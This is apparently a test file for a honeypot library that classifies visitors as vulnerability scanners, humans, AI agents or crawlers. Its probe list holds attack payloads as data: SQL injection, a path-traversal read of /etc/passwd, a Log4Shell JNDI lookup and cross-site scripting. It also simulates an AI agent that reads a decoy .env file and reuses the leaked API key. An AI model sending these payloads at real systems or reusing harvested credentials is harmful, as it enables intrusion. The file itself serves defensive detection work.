// Visitors vs AI agents vs vulnerability scanners, replayed through the real engine.
import { describe, expect, it } from 'vitest';
import { grab, hit, makeTrap, type Client } from './helpers.js';

const CHROME: Client = {
  ip: '203.0.113.50',
  ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  headers: {
    accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'accept-language': 'en-GB,en;q=0.9',
    'sec-ch-ua': '"Chromium";v="131", "Not_A Brand";v="24"',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'none',
    'sec-fetch-dest': 'document',
  },
};

const SCAN_PATHS = [
  '/wp-login.php',
  '/xmlrpc.php',
  '/wp-admin/install.php',
  '/.env',
  '/.env.production',
  '/.git/config',
  '/actuator/env',
  '/actuator/heapdump',
  '/phpinfo.php',
  '/server-status',
  '/api/openapi.json',
  '/graphql',
  '/backup/db.sql',
  '/debug',
  '/admin',
  '/login?user=admin%27%20OR%20%271%27%3D%271',
  '/api/internal/v1/users?file=../../../../etc/passwd',
  '/api/internal/v1/search?q=${jndi:ldap://x.example/a}',
  '/admin/users?q=<script>alert(1)</script>',
  '/.git/HEAD',
  '/actuator/mappings',
  '/wp-content/debug.log',
  '/config.json',
  '/.well-known/mcp.json',
];

async function session(trap: ReturnType<typeof makeTrap>['trap']) {
  const list = await trap.storage.listSessions();
  return (await trap.getSession(list[0]!.id))!;
}

describe('classification: who is this?', () => {
  it('vulnerability scanner: wordlist across stacks, payloads, parallel, tool named', async () => {
    const { trap } = makeTrap();
    const c: Client = {
      ip: '198.51.100.20',
      ua: 'Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))',
    };
    for (const p of SCAN_PATHS) await hit(trap, { ...c }, p); // no cookie kept, clock never advances: parallel
    const s = await session(trap);
    expect(s.score.category).toBe('scanner');
    expect(s.score.confidence).toBe('high');
    expect(s.score.tool).toBe('Nuclei');
    expect(s.signals.payloadKinds).toEqual(
      expect.arrayContaining([
        'SQL injection',
        'path traversal',
        'Log4Shell / JNDI',
        'cross-site scripting',
      ]),
    );
    expect(s.signals.stacks!.length).toBeGreaterThanOrEqual(5);
    expect(s.score.evidence!.scanner).toBeGreaterThan(s.score.evidence!['ai-agent']);
  });

  it('scanner with a spoofed browser User-Agent is still a scanner', async () => {
    const { trap } = makeTrap();
    const c: Client = { ip: '198.51.100.21', ua: CHROME.ua };
    for (const p of SCAN_PATHS) await hit(trap, { ...c }, p);
    const s = await session(trap);
    expect(s.score.category).toBe('scanner');
    expect(s.score.tool).toBeUndefined();
  });

  it('human visitor: real browser, JavaScript ran, a couple of requests', async () => {
    const { trap, clock } = makeTrap();
    const c = { ...CHROME, headers: { ...CHROME.headers } };
    const page = await hit(trap, c, '/wp-login.php');
    expect(page.body).toContain('sendBeacon');
    clock.t += 3000;
    await hit(trap, c, '/static/js/rum/collect', {
      method: 'POST',
      body: JSON.stringify({ t: clock.t, p: '/wp-login.php' }),
      contentType: 'text/plain;charset=UTF-8',
    });
    clock.t += 8000;
    await hit(trap, c, '/admin');
    const s = await session(trap);
    expect(s.score.category).toBe('human');
    expect(s.score.confidence).toBe('high');
    expect(s.score.categoryReasons!.human.map((r) => r.detail).join(' ')).toMatch(
      /JavaScript actually ran/,
    );
  });

  it('internet-wide scanners with a fake browser UA or none are not "human"', async () => {
    // Fingerprints seen on public decoy hosts: one or a few requests, no browser headers.
    const cases: Client[] = [
      {
        ip: '35.206.189.197',
        ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36',
      },
      { ip: '91.92.40.12', ua: 'Mozilla/5.0' },
      { ip: '66.132.172.205', ua: '' },
    ];
    for (const c of cases) {
      const { trap } = makeTrap({ paths: { include: ['/'] } });
      await hit(trap, c, '/');
      await hit(trap, c, '/favicon.ico');
      const s = await session(trap);
      expect(s.score.category, c.ua || '(no UA)').toBe('scanner');
      expect(s.score.evidence!.human).toBe(0);
    }
  });

  it('AI agent: reads content, reuses credentials, works through the flow', async () => {
    const { trap, clock } = makeTrap();
    const c: Client = { ip: '203.0.113.60', ua: 'python-httpx/0.27' };
    const env = await hit(trap, c, '/.env');
    clock.t += 6000;
    const sub = await hit(trap, c, '/login', {
      method: 'POST',
      body: 'username=admin&password=x',
      contentType: 'application/x-www-form-urlencoded',
    });
    clock.t += 7000;
    await hit(trap, c, grab(sub.body, /fallback flow at (\S+)<\/p>/));
    clock.t += 5000;
    await hit(trap, c, '/api/internal/v1/users', {
      headers: { 'x-api-key': grab(env.body, /INTERNAL_API_KEY=(\S+)/) },
    });
    const s = await session(trap);
    expect(s.score.category).toBe('ai-agent');
    expect(s.score.confidence).toBe('high');
    expect(s.score.classification).toBe('llm-agent'); // legacy label still consistent
  });

  it('crawler: an AI crawler that ignores robots.txt', async () => {
    const { trap } = makeTrap({ robots: { serve: true } });
    const c: Client = {
      ip: '203.0.113.70',
      ua: 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)',
    };
    await hit(trap, c, '/robots.txt');
    await hit(trap, c, '/api/openapi.json');
    const s = await session(trap);
    expect(s.score.category).toBe('crawler');
    expect(s.score.tool).toBe('OpenAI crawler');
  });

  it('distributed crawler: follows text links, but a new address per request, minutes apart', async () => {
    const { trap, clock } = makeTrap();
    const ua =
      'Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0.3 Mobile/15E148 Safari/604.1';
    // An agent that reads the page and walks the flow, quickly, from one address...
    const c: Client = { ip: '203.0.113.80', ua };
    const sub = await hit(trap, c, '/login', {
      method: 'POST',
      body: 'username=admin&password=x',
      contentType: 'application/x-www-form-urlencoded',
    });
    clock.t += 6000;
    let page = await hit(trap, c, grab(sub.body, /fallback flow at (\S+)<\/p>/));
    const agent = await session(trap);
    expect(agent.score.category).toBe('ai-agent');
    // ...is a crawler once each step comes from a new machine, half an hour later.
    for (let i = 0; i < 4; i++) {
      clock.t += 30 * 60_000;
      const next = /href="([^"]*step=[^"]*)"/.exec(page.body)?.[1]?.replace(/&amp;/g, '&');
      if (!next) break;
      page = await hit(trap, { ...c, ip: `198.51.100.${10 + i}` }, next);
    }
    const s = await session(trap);
    expect(s.ips.length).toBeGreaterThanOrEqual(4);
    expect(s.score.category).toBe('crawler');
    expect(s.score.tool).toBe('Rotating IPs');
  });

  it('UA rotation: fake browsers from one IP are a scanner; script clients acting on what they read are an agent', async () => {
    // A scanner cycling fake browser User-Agents, no cookies, no engagement.
    const scan = makeTrap();
    const browsers = [131, 130, 129, 128, 127, 126].map(
      (v) =>
        `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`,
    );
    for (const [i, p] of SCAN_PATHS.slice(0, 12).entries())
      await hit(scan.trap, { ip: '198.51.100.40', ua: browsers[i % browsers.length]! }, p);
    const sc = (await scan.trap.storage.listSessions()).map((x) => x.category);
    expect(sc).toContain('scanner');
    expect(sc).not.toContain('ai-agent');

    // An agent's scripts: curl, python-requests, httpx, aiohttp... reading the .env and using its key.
    const agent = makeTrap();
    const tools = [
      'curl/8.23.0',
      'python-requests/2.34.2',
      'python-httpx/0.29.0',
      'Python/3.14 aiohttp/3.14.5',
      'Python-urllib/3.14',
    ];
    const env = await hit(agent.trap, { ip: '198.51.100.41', ua: tools[0]! }, '/.env');
    const key = grab(env.body, /INTERNAL_API_KEY=(\S+)/);
    for (const [i, ua] of tools.entries()) {
      agent.clock.t += 400;
      await hit(agent.trap, { ip: '198.51.100.41', ua }, '/api/internal/v1/users', {
        headers: { 'x-api-key': key },
      });
      await hit(agent.trap, { ip: '198.51.100.41', ua }, `/api/internal/v1/users/${100 + i}`);
    }
    const sessions = await agent.trap.storage.listSessions();
    const full = await Promise.all(sessions.map((x) => agent.trap.getSession(x.id)));
    const user = full.find((x) => (x!.signals.canaryReuse ?? 0) > 0)!;
    expect(user.score.category).toBe('ai-agent');
    expect(JSON.stringify(user.score)).not.toMatch(/rotated User-Agents/);
    expect(JSON.stringify(user.score)).toMatch(/HTTP clients/);
  });

  it('keeps the scanner name when later requests in the session come from another client', async () => {
    const { trap } = makeTrap();
    const c = { ip: '198.51.100.42', ua: 'Fuzz Faster U Fool v2.1.0-dev' };
    await hit(trap, c, '/');
    for (const p of SCAN_PATHS.slice(0, 10)) await hit(trap, c, p);
    await hit(trap, { ...c, ua: 'python-requests/2.34.2' }, '/api/internal/v1/users');
    const all = await trap.storage.listSessions();
    expect(all).toHaveLength(1);
    const s = all[0]!;
    expect((await trap.getSession(s.id))!.userAgents).toContain('python-requests/2.34.2');
    expect(s.category).toBe('scanner');
    expect(s.tool).toBe('ffuf');
  });

  it('a single anonymous request stays unclassified', async () => {
    const { trap } = makeTrap();
    await hit(trap, { ip: '203.0.113.80', ua: 'curl/8.5' }, '/.env');
    const s = await session(trap);
    expect(s.score.category).toBe('unclassified');
  });

  it('decoy host: wordlist misses count as scanner evidence', async () => {
    const { trap } = makeTrap();
    const misses = [
      '/cgi-bin/luci',
      '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
      '/HNAP1',
      '/.aws/credentials',
      '/solr/admin/info/system',
      '/manager/html',
      '/boaform/admin/formLogin',
      '/owa/auth/logon.aspx',
    ];
    const req = (p: string) =>
      new Request(`https://decoy.test${p}`, { headers: { 'user-agent': 'Mozilla/5.0 zgrab/0.x' } });
    for (let i = 0; i < 4; i++)
      for (const p of misses) await trap.recordMiss(req(`${p}?n=${i}`), { ip: '198.51.100.30' });
    const s = await session(trap);
    expect(s.signals.misses).toBe(32);
    expect(s.score.category).toBe('scanner');
    expect(s.score.tool).toBe('ZGrab');
  });

  it('emits one "classified" alert per category reached, with the category on events', async () => {
    const { trap, events } = makeTrap();
    const c: Client = { ip: '198.51.100.22', ua: 'sqlmap/1.8.5#stable (https://sqlmap.org)' };
    for (const p of SCAN_PATHS) await hit(trap, { ...c }, p);
    const classified = events.filter((e) => e.alert?.rule === 'classified');
    expect(classified).toHaveLength(1);
    expect(classified[0]!.alert!.message).toMatch(/vulnerability scanner \(sqlmap\)/);
    expect(events.filter((e) => e.type === 'request').at(-1)!.category).toBe('scanner');
  });

  it('real-site traffic is counted, never stored per visitor', async () => {
    const { trap } = makeTrap();
    for (const ip of ['192.0.2.1', '192.0.2.2', '192.0.2.1'])
      await trap.handle(new Request('https://x.test/products'), { ip });
    await hit(trap, { ip: '192.0.2.9', ua: 'curl/8' }, '/.env');
    expect(trap.trafficStats()).toMatchObject({
      appRequests: 3,
      appVisitorsToday: 2,
      trapRequests: 1,
    });
    expect(await trap.storage.listSessions()).toHaveLength(1); // only the trap visitor
  });
});

describe('parallel requests from one client', () => {
  it('are all recorded (no lost updates) and still detected as parallel', async () => {
    const { createAgentTrap } = await import('../src/index.js');
    let resolveSleep: (() => void)[] = [];
    const trap = createAgentTrap(
      { secret: 's'.repeat(16), delay: { minMs: 1000, maxMs: 1000 } },
      {
        sinks: [],
        // Responses are held until we release them, like a real drip delay.
        sleep: () => new Promise<void>((r) => resolveSleep.push(r)),
      },
    );
    const ua = {
      'user-agent':
        'Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))',
    };
    const paths = [
      '/.env',
      '/.git/config',
      '/wp-login.php',
      '/actuator/env',
      '/phpinfo.php',
      '/server-status',
      '/graphql',
      '/debug',
    ];
    const inflight = paths.map((p) =>
      trap.handle(new Request(`https://x.test${p}`, { headers: ua }), { ip: '198.51.100.40' }),
    );
    await new Promise((r) => setTimeout(r, 50));
    expect(resolveSleep.length).toBe(paths.length); // all 8 waiting in the delay at the same time
    resolveSleep.forEach((r) => r());
    await Promise.all(inflight);
    const s = (await trap.getSession((await trap.storage.listSessions())[0]!.id))!;
    expect(s.requestCount).toBe(paths.length);
    expect(s.signals.parallelRequests).toBe(paths.length - 1);
    resolveSleep = [];
  });
});
